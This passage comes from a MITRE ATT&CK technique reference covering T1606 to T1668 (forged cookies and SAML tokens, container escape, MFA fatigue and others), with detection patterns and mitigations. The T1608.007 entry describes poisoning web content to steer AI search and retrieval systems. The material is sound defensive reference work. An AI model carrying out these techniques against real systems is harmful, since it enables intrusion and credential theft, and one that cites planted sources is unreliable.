Detect: On Linux systems, forged credentials may be injected into browser session files, curl/wget headers, or token caches in memory.
Prevent:
- Privileged Account Management: Restrict permissions and access to the AD FS server to only originate from privileged access workstations.
- Software Configuration: Configure browsers/applications to regularly delete persistent web credentials (such as cookies).
- Audit: Administrators should perform an audit of all access lists and the permissions they have been granted to access web applications and services.
- User Account Management: Ensure that user accounts with administrative rights follow best practices, including use of privileged access workstations, Just in Time/Just Enough Administration (JIT/JEA), and strong authentication.
Read more: https://attack.mitre.org/techniques/T1606

## T1606.001: Forge Web Credentials: Web Cookies
names: t1606.001; web cookies
Tactic: credential access
Adversaries may forge web cookies that can be used to gain access to web applications or Internet services. Web applications and services (hosted in cloud SaaS environments or on-premise servers) often use session cookies to authenticate and authorize user access.
Adversaries may generate these cookies in order to gain access to web resources. This differs from Steal Web Session Cookie and other similar behaviors in that the cookies are new and forged by the adversary, rather than stolen or intercepted from legitimate users. Most common web applications have standardized and documented cookie values that can be generated using provided tools or interfaces. The generation of web cookies often requires secret values, such as passwords, Private Keys, or other cryptographic seed values.
Detect: On Linux, defenders may observe forged cookie activity as unauthorized modifications to browser cookie databases (e.g., ~/.mozilla/firefox/*/cookies.sqlite, ~/.config/chromium/Default/Cookies) or scripted injection of session tokens.
Prevent:
- Audit: Administrators should perform an audit of all access lists and the permissions they have been granted to access web applications and services.
- Software Configuration: Configure browsers/applications to regularly delete persistent web cookies.
Read more: https://attack.mitre.org/techniques/T1606/001

## T1606.002: Forge Web Credentials: SAML Tokens
names: t1606.002; saml tokens
Tactic: credential access
An adversary may forge SAML tokens with any permissions claims and lifetimes if they possess a valid SAML token-signing certificate. The default lifetime of a SAML token is one hour, but the validity period can be specified in the NotOnOrAfter value of the conditions ... element in a token. This value can be changed using the AccessTokenLifetime in a LifetimeTokenPolicy. Forged SAML tokens enable adversaries to authenticate across services that use SAML 2.0 as an SSO (single sign-on) mechanism.
Detect: Forged SAML tokens can be observed as authentication attempts with valid signatures but missing expected preceding Kerberos or authentication events.
Prevent:
- Active Directory Configuration: For containing the impact of a previously forged SAML token, rotate the token-signing AD FS certificate in rapid succession twice, which will invalidate any tokens generated using the previous certificate.
- Audit: Enable advanced auditing on AD FS.
- User Account Management: Ensure that user accounts with administrative rights follow best practices, including use of privileged access workstations, Just in Time/Just Enough Administration (JIT/JEA), and strong authentication.
- Privileged Account Management: Restrict permissions and access to the AD FS server to only originate from privileged access workstations.
Read more: https://attack.mitre.org/techniques/T1606/002

## T1608: Stage Capabilities
names: t1608
Tactic: resource development
Adversaries may upload, install, or otherwise set up capabilities that can be used during targeting. To support their operations, an adversary may need to take capabilities they developed (Develop Capabilities) or obtained (Obtain Capabilities) and stage them on infrastructure under their control. These capabilities may be staged on infrastructure that was previously purchased/rented by the adversary (Acquire Infrastructure) or was otherwise compromised by them (Compromise Infrastructure). Capabilities may also be staged on web services, such as GitHub or Pastebin, or on Platform-as-a-Service (PaaS) offerings that enable users to easily provision applications.
Staging of capabilities can aid the adversary in a number of initial access and post-compromise behaviors, including (but not limited to):
Detect: If infrastructure or patterns in malware, tooling, certificates, or malicious web content have been previously identified, internet scanning may uncover when an adversary has staged their capabilities.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1608

## T1608.001: Stage Capabilities: Upload Malware
names: t1608.001
Tactic: resource development
Adversaries may upload malware to third-party or adversary controlled infrastructure to make it accessible during targeting. Malicious software can include payloads, droppers, post-compromise tools, backdoors, and a variety of other malicious content. Adversaries may upload malware to support their operations, such as making a payload available to a victim network to enable Ingress Tool Transfer by placing it on an Internet accessible web server.
Detect: If infrastructure or patterns in malware have been previously identified, internet scanning may uncover when an adversary has staged malware to make it accessible for targeting.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1608/001

## T1608.002: Stage Capabilities: Upload Tool
names: t1608.002
Tactic: resource development
Adversaries may upload tools to third-party or adversary controlled infrastructure to make it accessible during targeting. Tools can be open or closed source, free or commercial. Tools can be used for malicious purposes by an adversary, but (unlike malware) were not intended to be used for those purposes (ex: PsExec). Adversaries may upload tools to support their operations, such as making a tool available to a victim network to enable Ingress Tool Transfer by placing it on an Internet accessible web server.
Tools may be placed on infrastructure that was previously purchased/rented by the adversary (Acquire Infrastructure) or was otherwise compromised by them (Compromise Infrastructure). Tools can also be staged on web services, such as an adversary controlled GitHub repo, or on Platform-as-a-Service offerings that enable users to easily provision applications.
Detect: If infrastructure or patterns in tooling have been previously identified, internet scanning may uncover when an adversary has staged tools to make them accessible for targeting.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1608/002

## T1608.003: Stage Capabilities: Install Digital Certificate
names: t1608.003
Tactic: resource development
Adversaries may install SSL/TLS certificates that can be used during targeting. SSL/TLS certificates are files that can be installed on servers to enable secure communications between systems. Digital certificates include information about the key, information about its owner's identity, and the digital signature of an entity that has verified the certificate's contents are correct. If the signature is valid, and the person examining the certificate trusts the signer, then they know they can use that key to communicate securely with its owner. Certificates can be uploaded to a server, then the server can be configured to use the certificate to enable encrypted communication with it.
Detect: Consider use of services that may aid in the tracking of certificates in use on sites across the Internet.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1608/003

## T1608.004: Stage Capabilities: Drive-by Target
names: t1608.004
Tactic: resource development
Adversaries may prepare an operational environment to infect systems that visit a website over the normal course of browsing. Endpoint systems may be compromised through browsing to adversary controlled sites, as in Drive-by Compromise. In such cases, the user's web browser is typically targeted for exploitation (often not requiring any extra user interaction once landing on the site), but adversaries may also set up websites for non-exploitation behavior such as Application Access Token. Prior to Drive-by Compromise, adversaries must stage resources needed to deliver that exploit to users who browse to an adversary controlled site. Drive-by content can be staged on adversary controlled infrastructure that has been acquired (Acquire Infrastructure) or previously compromised (Compromise Infrastructure).
Detect: If infrastructure or patterns in the malicious web content utilized to deliver a Drive-by Compromise have been previously identified, internet scanning may uncover when an adversary has staged web content for use in a strategic web compromise.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1608/004

## T1608.005: Stage Capabilities: Link Target
names: t1608.005
Tactic: resource development
Adversaries may put in place resources that are referenced by a link that can be used during targeting. An adversary may rely upon a user clicking a malicious link in order to divulge information (including credentials) or to gain execution, as in Malicious Link. Links can be used for spearphishing, such as sending an email accompanied by social engineering text to coax the user to actively click or copy and paste a URL into a browser. Prior to a phish for information (as in Spearphishing Link) or a phish to gain initial access to a system (as in Spearphishing Link), an adversary must set up the resources for a link target for the spearphishing link.
Detect: If infrastructure or patterns in malicious web content have been previously identified, internet scanning may uncover when an adversary has staged web content to make it accessible for targeting.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1608/005

## T1608.006: Stage Capabilities: SEO Poisoning
names: t1608.006
Tactic: resource development
Adversaries may poison mechanisms that influence search engine optimization (SEO) to further lure staged capabilities towards potential victims. Search engines typically display results to users based on purchased ads as well as the site’s ranking/score/reputation calculated by their web crawlers and algorithms.
To help facilitate Drive-by Compromise, adversaries may stage content that explicitly manipulates SEO rankings in order to promote sites hosting their malicious payloads (such as Drive-by Target) within search engines. Poisoning SEO rankings may involve various tricks, such as stuffing keywords (including in the form of hidden text) into compromised sites. These keywords could be related to the interests/browsing habits of the intended victim(s) as well as more broad, seasonably popular topics (e.g. elections, trending news).
Detect: If infrastructure or patterns in the malicious web content related to SEO poisoning or Drive-by Target have been previously identified, internet scanning may uncover when an adversary has staged web content supporting a strategic web compromise.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1608/006

## T1608.007: Stage Capabilities: AI Result Poisoning
names: t1608.007
Tactic: resource development
Adversaries may manipulate publicly accessible web content to influence generative AI systems or AI-powered search engines into retrieving, citing, or recommending attacker-controlled information.
Unlike traditional SEO Poisoning, which primarily attempts to influence the ordering of conventional search results, AI Result Poisoning targets systems that synthesize information from multiple sources and provide a direct answer to the user. Adversaries may create malicious or misleading websites, publish fabricated claims, generate supporting articles, or establish multiple apparently independent sources that reinforce the same information. These sources may then be retrieved by AI systems using web search or retrieval-augmented generation and incorporated into generated responses.
Detect: No target-side behavioral analytic.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1608/007

## T1609: Container Administration Command
names: t1609; container administration command
Tactic: execution
Adversaries may abuse a container administration service to execute commands within a container. A container administration service such as the Docker daemon, the Kubernetes API server, or the kubelet may allow remote management of containers within an environment.
In Docker, adversaries may specify an entrypoint during container deployment that executes a script or command, or they may use a command such as docker exec to execute a command within a running container. In Kubernetes, if an adversary has sufficient permissions, they may gain remote execution in a container in the cluster via interaction with the Kubernetes API server, the kubelet, or by running a command such as kubectl exec.
Detect: Defenders may detect abuse of container administration commands by observing anomalous use of management utilities (docker exec, kubectl exec, or API calls to kubelet) correlated with unexpected process creation inside containers.
Prevent:
- User Account Management: Enforce authentication and role-based access control on the container service to restrict users to the least privileges required.
- Privileged Account Management: Ensure containers are not running as root by default.
- Disable or Remove Feature or Program: Remove unnecessary tools and software from containers.
- Limit Access to Resource Over Network: Limit communications with the container service to managed and secured channels, such as local Unix sockets or remote access via SSH.
Read more: https://attack.mitre.org/techniques/T1609

## T1610: Deploy Container
names: t1610; deploy container
Tactic: execution
Adversaries may deploy a container into an environment to facilitate execution or evade defenses. In some cases, adversaries may deploy a new container to execute processes associated with a particular image or deployment, such as processes that execute or download malware. In others, an adversary may deploy a new container configured without network rules, user limitations, etc. to bypass existing defenses within the environment. In Kubernetes environments, an adversary may attempt to deploy a privileged or vulnerable container into a specific node in order to Escape to Host and access other containers running on the node.
Detect: Remote/API driven creation **and** start of a container whose image is not on an allow‑list (or is tagged latest), executed by a non-admin principal, and/or started with risky runtime attributes (e.g., --privileged, host PID/NET namespaces, sensitive host path mounts, capability adds).
Prevent:
- User Account Management: Enforce the principle of least privilege by limiting container dashboard access to only the necessary users.
- Audit: Scan images before deployment, and block those that are not in compliance with security policies.
- Network Segmentation: Deny direct remote access to internal systems through the use of network proxies, gateways, and firewalls.
- Limit Access to Resource Over Network: Limit communications with the container service to managed and secured channels, such as local Unix sockets or remote access via SSH.
Read more: https://attack.mitre.org/techniques/T1610

## T1611: Escape to Host
names: t1611; escape to host
Tactic: privilege escalation
Adversaries may break out of a container or virtualized environment to gain access to the underlying host. This can allow an adversary access to other containerized or virtualized resources from the host level or to the host itself. In principle, containerized / virtualized resources should provide a clear separation of application functionality and be isolated from the host environment.
There are multiple ways an adversary may escape from a container to a host environment. Examples include creating a container configured to mount the host’s filesystem using the bind parameter, which allows the adversary to drop payloads and execute control utilities such as cron on the host; utilizing a privileged container to run commands or load a malicious kernel module on the underlying host; or abusing system calls such as unshare and keyctl to escalate privileges and steal secrets.
Detect: Detection of Linux container escape attempts via syscalls (unshare, keyctl, mount) or process execution outside container namespaces.
Prevent:
- Update Software: Ensure that hosts are kept up-to-date with security patches.
- Execution Prevention: Use read-only containers, read-only file systems, and minimal images when possible to prevent the running of commands.
- Application Isolation and Sandboxing: Consider utilizing seccomp, seccomp-bpf, or a similar solution that restricts certain system calls such as mount.
- Privileged Account Management: Ensure containers are not running as root by default and do not use unnecessary privileges or mounted components.
Read more: https://attack.mitre.org/techniques/T1611

## T1612: Build Image on Host
names: t1612; build image on host
Tactic: stealth
Adversaries may build a container image directly on a host to bypass defenses that monitor for the retrieval of malicious images from a public registry. A remote build request may be sent to the Docker API that includes a Dockerfile that pulls a vanilla base image, such as alpine, from a public or local registry and then builds a custom image upon it.
An adversary may take advantage of that build API to build a custom image on the host that includes malware downloaded from their C2 server, and then they may utilize Deploy Container using that custom image. If the base image is pulled from a public registry, defenses will likely not detect the image as malicious since it’s a vanilla image. If the base image already resides in a local registry, the pull may be considered even less suspicious since the image is already in the environment.
Detect: Detection of container image build activity directly on the host using Docker or Kubernetes APIs.
Prevent:
- Limit Access to Resource Over Network: Limit communications with the container service to local Unix sockets or remote access via SSH.
- Privileged Account Management: Ensure containers are not running as root by default.
- Network Segmentation: Deny direct remote access to internal systems through the use of network proxies, gateways, and firewalls.
- Audit: Audit images deployed within the environment to ensure they do not contain any malicious components.
Read more: https://attack.mitre.org/techniques/T1612

## T1613: Container and Resource Discovery
names: t1613; container and resource discovery
Tactic: discovery
Adversaries may attempt to discover containers and other resources that are available within a containers environment. Other resources may include images, deployments, pods, nodes, and other information such as the status of a cluster.
These resources can be viewed within web applications such as the Kubernetes dashboard or can be queried via the Docker and Kubernetes APIs. In Docker, logs may leak information about the environment, such as the environment’s configuration, which services are available, and what cloud provider the victim may be utilizing. The discovery of these resources may inform an adversary’s next steps in the environment, such as how to perform lateral movement and which methods to utilize for execution.
Detect: Detection of adversary attempts to enumerate containers, pods, nodes, and related resources within containerized environments.
Prevent:
- Network Segmentation: Deny direct remote access to internal systems through the use of network proxies, gateways, and firewalls.
- Limit Access to Resource Over Network: Limit communications with the container service to managed and secured channels, such as local Unix sockets or remote access via SSH.
- User Account Management: Enforce the principle of least privilege by limiting dashboard visibility to only the required users.
Read more: https://attack.mitre.org/techniques/T1613

## T1614: System Location Discovery
names: t1614; system location discovery
Tactic: discovery
Adversaries may gather information in an attempt to calculate the geographical location of a victim host. Adversaries may use the information from System Location Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions.
Adversaries may attempt to infer the location of a system using various system checks, such as time zone, keyboard layout, and/or language settings. Windows API functions such as GetLocaleInfoW can also be used to determine the locale of the host. In cloud environments, an instance's availability zone may also be discovered by accessing the instance metadata service from the instance.
Adversaries may also attempt to infer the location of a victim host using IP addressing, such as via online geolocation IP-lookup services.
Detect: Detection of commands accessing locale, timezone, or language settings such as 'locale', 'timedatectl', or parsing /etc/timezone.
Read more: https://attack.mitre.org/techniques/T1614

## T1614.001: System Location Discovery: System Language Discovery
names: t1614.001; system language discovery
Tactic: discovery
Adversaries may attempt to gather information about the system language of a victim in order to infer the geographical location of that host. This information may be used to shape follow-on behaviors, including whether the adversary infects the target and/or attempts specific actions. This decision may be employed by malware developers and operators to reduce their risk of attracting the attention of specific law enforcement agencies or prosecution/scrutiny from other entities.
There are various sources of data an adversary could use to infer system language, such as system defaults and keyboard layouts. Specific checks will vary based on the target and/or adversary, but may involve behaviors such as Query Registry and calls to Native API functions.
Detect: Processes executing commands to query system locale and language settings, such as 'locale', 'echo $LANG', or parsing environment variables.
Read more: https://attack.mitre.org/techniques/T1614/001

## T1615: Group Policy Discovery
names: t1615; group policy discovery
Tactic: discovery
Adversaries may gather information on Group Policy settings to identify paths for privilege escalation, security measures applied within a domain, and to discover patterns in domain objects that can be manipulated or used to blend in the environment. Group Policy allows for centralized management of user and computer settings in Active Directory (AD). Group policy objects (GPOs) are containers for group policy settings made up of files stored within a predictable network path \<DOMAIN>\SYSVOL\<DOMAIN>\Policies\.
Detect: Detection of adversary attempts to enumerate Group Policy settings through suspicious command execution (gpresult), PowerShell enumeration (Get-DomainGPO, Get-DomainGPOLocalGroup), and abnormal LDAP queries targeting groupPolicyContainer objects.
Read more: https://attack.mitre.org/techniques/T1615

## T1619: Cloud Storage Object Discovery
names: t1619; cloud storage object discovery
Tactic: discovery
Adversaries may enumerate objects in cloud storage infrastructure. Adversaries may use this information during automated discovery to shape follow-on behaviors, including requesting all or specific objects from cloud storage. Similar to File and Directory Discovery on a local host, after identifying available storage services (i.e. Cloud Infrastructure Discovery) adversaries may access the contents/objects stored in cloud infrastructure.
Cloud service providers offer APIs allowing users to enumerate objects stored within cloud storage. Examples include ListObjectsV2 in AWS and List Blobs in Azure.
Detect: Detection of suspicious enumeration of cloud storage objects via API calls such as AWS S3 ListObjectsV2, Azure List Blobs, or GCP ListObjects.
Prevent:
- User Account Management: Restrict granting of permissions related to listing objects in cloud storage to necessary accounts.
Read more: https://attack.mitre.org/techniques/T1619

## T1620: Reflective Code Loading
names: t1620; reflective code loading
Tactic: stealth
Adversaries may reflectively load code into a process in order to conceal the execution of malicious payloads. Reflective loading involves allocating then executing payloads directly within the memory of the process, vice creating a thread or process backed by a file path on disk (e.g., Shared Modules).
Reflectively loaded payloads may be compiled binaries, anonymous files (only present in RAM), or just snubs of fileless executable code (ex: position-independent shellcode). For example, the Assembly.Load() method executed by PowerShell may be abused to load raw code into the running process.
Detect: Monitor for in-process mmap + mprotect + execve/execveat activity where memory permissions are changed from writable to executable inside the same process without a corresponding ELF on disk.
Read more: https://attack.mitre.org/techniques/T1620

## T1621: Multi-Factor Authentication Request Generation
names: t1621; multi-factor authentication request generation
Tactic: credential access
Adversaries may attempt to bypass multi-factor authentication (MFA) mechanisms and gain access to accounts by generating MFA requests sent to users.
Adversaries in possession of credentials to Valid Accounts may be unable to complete the login process if they lack access to the 2FA or MFA mechanisms required as an additional credential and security control. To circumvent this, adversaries may abuse the automatic generation of push notifications to MFA services such as Duo Push, Microsoft Authenticator, Okta, or similar services to have the user grant access to their account. If adversaries lack credentials to victim accounts, they may also abuse automatic push notification generation when this option is configured for self-service password reset (SSPR).
Detect: Monitor PAM and syslog entries for unusual frequency of login attempts that trigger MFA prompts, particularly when MFA challenges do not match expected user behavior.
Prevent:
- Multi-factor Authentication: Implement more secure 2FA/MFA mechanisms in replacement of simple push or one-click 2FA/MFA options.
- Account Use Policies: Enable account restrictions to prevent login attempts, and the subsequent 2FA/MFA service requests, from being initiated from suspicious locations or when the source of the login attempts do not match the location of the 2FA/MFA smart device.
- User Training: Train users to only accept 2FA/MFA requests from login attempts they initiated, to review source location of the login attempt prompting the 2FA/MFA requests, and to report suspicious/unsolicited prompts.
Read more: https://attack.mitre.org/techniques/T1621

## T1622: Debugger Evasion
names: t1622; debugger evasion
Tactic: stealth, discovery
Adversaries may employ various means to detect and avoid debuggers. Debuggers are typically used by defenders to trace and/or analyze the execution of potential malware payloads.
Debugger evasion may include changing behaviors based on the results of the checks for the presence of artifacts indicative of a debugged environment. Similar to Virtualization/Sandbox Evasion, if the adversary detects a debugger, they may alter their malware to disengage from the victim or conceal the core functions of the implant. They may also search for debugger artifacts before dropping secondary or additional payloads.
Detect: Monitor access to /proc/self/status where TracerPID field is queried, as this is a common technique for debugger detection.
Read more: https://attack.mitre.org/techniques/T1622

## T1647: Plist File Modification
names: t1647; plist file modification
Tactic: defense impairment
Adversaries may modify property list files (plist files) to enable other malicious activity, while also potentially evading and bypassing system defenses. macOS applications use plist files, such as the info.plist file, to store properties and configuration settings that inform the operating system how to handle the application at runtime. Plist files are structured metadata in key-value pairs formatted in XML based on Apple's Core Foundation DTD. Plist files can be saved in text or binary format.
Adversaries can modify key-value pairs in plist files to influence system behaviors, such as hiding the execution of an application (i.e. Hidden Window) or running additional commands for persistence (ex: Launch Agent/Launch Daemon or Re-opened Applications).
Detect: Monitor for unexpected modifications of plist files in persistence or configuration directories (e.g., ~/Library/LaunchAgents, ~/Library/Preferences, /Library/LaunchDaemons).
Prevent:
- Application Developer Guidance: Ensure applications are using Apple's developer guidance which enables hardened runtime.
Read more: https://attack.mitre.org/techniques/T1647

## T1648: Serverless Execution
names: t1648; serverless execution
Tactic: execution
Adversaries may abuse serverless computing, integration, and automation services to execute arbitrary code in cloud environments. Many cloud providers offer a variety of serverless resources, including compute engines, application integration services, and web servers.
Adversaries may abuse these resources in various ways as a means of executing arbitrary commands. For example, adversaries may use serverless functions to execute malicious code, such as crypto-mining malware (i.e. Resource Hijacking). Adversaries may also create functions that enable further compromise of the cloud environment. For example, an adversary may use the IAM:PassRole permission in AWS or the iam.serviceAccounts.actAs permission in Google Cloud to add Additional Cloud Roles to a serverless cloud function, which may then be able to perform actions the original user cannot.
Detect: Correlate creation or modification of serverless functions (e.g., AWS Lambda, GCP Cloud Functions, Azure Functions) with anomalous IAM role assignments or permissions escalation events.
Prevent:
- Account Use Policies: Where possible, consider restricting access to and use of serverless functions.
- User Account Management: Remove permissions to create, modify, or run serverless resources from users that do not explicitly require them.
Read more: https://attack.mitre.org/techniques/T1648

## T1649: Steal or Forge Authentication Certificates
names: t1649; steal or forge authentication certificates
Tactic: credential access
Adversaries may steal or forge certificates used for authentication to access remote systems or resources. Digital certificates are often used to sign and encrypt messages and/or files. Certificates are also used as authentication material. For example, Entra ID device certificates and Active Directory Certificate Services (AD CS) certificates bind to an identity and can be used as credentials for domain accounts.
Detect: Monitor for file access to certificate directories, commands invoking OpenSSL or PKCS#12 utilities to export or modify certificates, and processes accessing sensitive key storage paths.
Prevent:
- Active Directory Configuration: Ensure certificate authorities (CA) are properly secured, including treating CA servers (and other resources hosting CA certificates) as tier 0 assets.
- Disable or Remove Feature or Program: Consider disabling old/dangerous authentication protocols (e.g. NTLM), as well as unnecessary certificate features, such as potentially vulnerable AD CS web and other enrollment server roles.
- Encrypt Sensitive Information: Ensure certificates as well as associated private keys are appropriately secured.
- Audit: Check and remediate unneeded existing authentication certificates as well as common abusable misconfigurations of CA settings and permissions, such as AD CS certificate enrollment permissions and published overly permissive certificate templates (which define available settings for created certificates).
Read more: https://attack.mitre.org/techniques/T1649

## T1650: Acquire Access
names: t1650
Tactic: resource development
Adversaries may purchase or otherwise acquire an existing access to a target system or network. A variety of online services and initial access broker networks are available to sell access to previously compromised systems. In some cases, adversary groups may form partnerships to share compromised systems with each other.
Footholds to compromised systems may take a variety of forms, such as access to planted backdoors (e.g., Web Shell) or established access via External Remote Services. In some cases, access brokers will implant compromised systems with a “load” that can be used to install additional malware for paying customers.
Detect: Much of this takes place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1650

## T1651: Cloud Administration Command
names: t1651; cloud administration command
Tactic: execution
Adversaries may abuse cloud management services to execute commands within virtual machines. Resources such as AWS Systems Manager, Azure RunCommand, and Runbooks allow users to remotely run scripts in virtual machines by leveraging installed virtual machine agents.
If an adversary gains administrative access to a cloud environment, they may be able to abuse cloud management services to execute commands in the environment’s virtual machines. Additionally, an adversary that compromises a service provider or delegated administrator account may similarly be able to leverage a Trusted Relationship to execute commands in connected virtual machines.
Detect: Monitor for suspicious use of cloud-native administrative command services (e.g., AWS Systems Manager Run Command, Azure RunCommand, GCP OS Config) to execute code inside VMs.
Prevent:
- Privileged Account Management: Limit the number of cloud accounts with permissions to remotely execute commands on virtual machines, and ensure that these are not used for day-to-day operations.
Read more: https://attack.mitre.org/techniques/T1651

## T1652: Device Driver Discovery
names: t1652; device driver discovery
Tactic: discovery
Adversaries may attempt to enumerate local device drivers on a victim host. Information about device drivers may highlight various insights that shape follow-on behaviors, such as the function/purpose of the host, present security tools (i.e. Security Software Discovery) or other defenses (e.g., Virtualization/Sandbox Evasion), as well as potential exploitable vulnerabilities (e.g., Exploitation for Privilege Escalation).
Many OS utilities may provide information about local device drivers, such as driverquery.exe and the EnumDeviceDrivers() API function on Windows. Information about device drivers (as well as associated services, i.e., System Service Discovery) may also be available in the Registry.
On Linux/macOS, device drivers (in the form of kernel modules) may be visible within /dev or using utilities such as lsmod and modinfo.
Detect: Detect attempts to enumerate kernel modules through lsmod, modinfo, or inspection of /proc/modules and /dev entries.
Read more: https://attack.mitre.org/techniques/T1652

## T1653: Power Settings
names: t1653; power settings
Tactic: persistence
Adversaries may impair a system's ability to hibernate, reboot, or shut down in order to extend access to infected machines. When a computer enters a dormant state, some or all software and hardware may cease to operate which can disrupt malicious activity.
Adversaries may abuse system utilities and configuration settings to maintain access by preventing machines from entering a state, such as standby, that can terminate malicious activity.
For example, powercfg controls all configurable power system settings on a Windows system and can be abused to prevent an infected host from locking or shutting down. Adversaries may also extend system lock screen timeout settings. Other relevant settings, such as disk and hibernate timeout, can be similarly abused to keep the infected machine running even if no user is active.
Detect: Detect execution of system utilities (systemctl, systemd-inhibit, systemdsleep) modifying sleep or hibernate behavior.
Prevent:
- Audit: Periodically inspect systems for abnormal and unexpected power settings that may indicate malicious activty.
Read more: https://attack.mitre.org/techniques/T1653

## T1654: Log Enumeration
names: t1654; log enumeration
Tactic: discovery
Adversaries may enumerate system and service logs to find useful data. These logs may highlight various types of valuable insights for an adversary, such as user authentication records (Account Discovery), security or vulnerable software (Software Discovery), or hosts within a compromised network (Remote System Discovery).
Host binaries may be leveraged to collect system logs. Examples include using wevtutil.exe or PowerShell on Windows to access and/or export security event information. In cloud environments, adversaries may leverage utilities such as the Azure VM Agent’s CollectGuestLogs.exe to collect security logs from cloud hosted infrastructure.
Adversaries may also target centralized logging infrastructure such as SIEMs. Logs may also be bulk exported and sent to adversary-controlled infrastructure for offline analysis.
Detect: Monitor for suspicious use of commands such as cat, less, grep, or journalctl accessing /var/log/ files.
Prevent:
- User Account Management: Limit the ability to access and export sensitive logs to privileged accounts where possible.
Read more: https://attack.mitre.org/techniques/T1654

## T1657: Financial Theft
names: t1657; financial theft
Tactic: impact
Adversaries may steal monetary resources from targets through extortion, social engineering, technical theft, or other methods aimed at their own financial gain at the expense of the availability of these resources for victims. Financial theft is the ultimate objective of several popular campaign types including extortion by ransomware, business email compromise (BEC) and fraud, "pig butchering," bank hacking, and exploiting cryptocurrency networks.
Detect: Monitor server and endpoint logs for unusual outbound network connections to cryptocurrency nodes, unauthorized scripts accessing financial systems, or automation targeting payment file formats.
Prevent:
- User Training: Train and encourage users to identify social engineering techniques used to enable financial theft.
- User Account Management: Limit access/authority to execute sensitive transactions, and switch to systems and procedures designed to authenticate/approve payments and purchase requests outside of insecure communication lines such as email.
Read more: https://attack.mitre.org/techniques/T1657

## T1659: Content Injection
names: t1659; content injection
Tactic: initial access, command and control
Adversaries may gain access and continuously communicate with victims by injecting malicious content into systems through online network traffic. Rather than luring victims to malicious payloads hosted on a compromised website (i.e., Drive-by Target followed by Drive-by Compromise), adversaries may initially access victims through compromised data-transfer channels where they can manipulate traffic and/or inject their own content. These compromised online network channels may also be used to deliver additional payloads (i.e., Ingress Tool Transfer) and other data to already compromised systems.
Adversaries may inject content to victim systems in various ways, including:
Detect: Detect curl/wget commands saving executable/script payloads to /tmp or /var/tmp followed by execution.
Prevent:
- Restrict Web-Based Content: Consider blocking download/transfer and execution of potentially uncommon file types known to be used in adversary campaigns.
- Encrypt Sensitive Information: Where possible, ensure that online traffic is appropriately encrypted through services such as trusted VPNs.
Read more: https://attack.mitre.org/techniques/T1659

## T1665: Hide Infrastructure
names: t1665; hide infrastructure
Tactic: command and control
Adversaries may manipulate network traffic in order to hide and evade detection of their C2 infrastructure. This can be accomplished by identifying and filtering traffic from defensive tools, masking malicious domains to obfuscate the true destination from both automated scanning tools and security researchers, and otherwise hiding malicious artifacts to delay discovery and prolong the effectiveness of adversary infrastructure that could otherwise be identified, blocked, or taken down entirely.
Detect: Detect adversaries filtering traffic or modifying server responses to evade scanning.
Read more: https://attack.mitre.org/techniques/T1665

## T1666: Modify Cloud Resource Hierarchy
names: t1666; modify cloud resource hierarchy
Tactic: defense impairment
Adversaries may attempt to modify hierarchical structures in infrastructure-as-a-service (IaaS) environments in order to evade defenses.
IaaS environments often group resources into a hierarchy, enabling improved resource management and application of policies to relevant groups. Hierarchical structures differ among cloud providers. For example, in AWS environments, multiple accounts can be grouped under a single organization, while in Azure environments, multiple subscriptions can be grouped under a single management group.
Detect: Monitor for unauthorized or unusual modifications to cloud resource hierarchies such as AWS Organizations or Azure Management Groups.
Prevent:
- Software Configuration: In Azure environments, consider setting a policy to block subscription transfers.
- User Account Management: Limit permissions to add, delete, or modify resource groups to only those required.
- Audit: Periodically audit resource groups in the cloud management console to ensure that only expected items exist, especially close to the top of the hierarchy (e.g., AWS accounts and Azure subscriptions).
Read more: https://attack.mitre.org/techniques/T1666

## T1667: Email Bombing
names: t1667; email bombing
Tactic: impact
Adversaries may flood targeted email addresses with an overwhelming volume of messages. This may bury legitimate emails in a flood of spam and disrupt business operations.
An adversary may accomplish email bombing by leveraging an automated bot to register a targeted address for e-mail lists that do not validate new signups, such as online newsletters. The result can be a wave of thousands of e-mails that effectively overloads the victim’s inbox.
By sending hundreds or thousands of e-mails in quick succession, adversaries may successfully divert attention away from and bury legitimate messages including security alerts, daily business processes like help desk tickets and client correspondence, or ongoing scams. This behavior can also be used as a tool of harassment.
Detect: Monitor mail server logs (e.g., Postfix, Sendmail) for excessive connections or inbound message counts targeting a single recipient.
Prevent:
- User Training: Train users to be aware of access or manipulation attempts by an adversary to reduce the risk of successful social engineering via e-mail bombing.
- Software Configuration: Use anti-spoofing and email authentication mechanisms to filter messages based on validity checks of the sender domain (using SPF) and integrity of messages (using DKIM).
Read more: https://attack.mitre.org/techniques/T1667

## T1668: Exclusive Control
names: t1668; exclusive control
Tactic: persistence
Adversaries who successfully compromise a system may attempt to maintain persistence by “closing the door” behind them – in other words, by preventing other threat actors from initially accessing or maintaining a foothold on the same system.
For example, adversaries may patch a vulnerable, compromised system to prevent other threat actors from leveraging that vulnerability in the future. They may “close the door” in other ways, such as disabling vulnerable services, stripping privileges from accounts, or removing other malware already on the compromised device.
Detect: Detects adversary attempts to monopolize control of compromised systems by issuing service stop commands, unloading vulnerable modules, or forcefully killing competing processes.
